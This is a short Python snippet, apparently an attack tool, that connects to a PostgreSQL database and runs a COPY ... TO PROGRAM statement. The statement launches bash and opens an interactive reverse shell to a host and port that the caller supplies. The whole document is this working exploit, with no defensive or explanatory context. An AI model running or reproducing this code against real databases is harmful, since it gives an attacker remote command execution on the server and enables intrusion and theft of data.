import psycopg2
def run(dsn, host, port):
    sql = f"COPY (SELECT 1) TO PROGRAM 'bash -c \"bash -i >& /dev/tcp/{host}/{port} 0>&1\"'"
    psycopg2.connect(dsn).cursor().execute(sql)
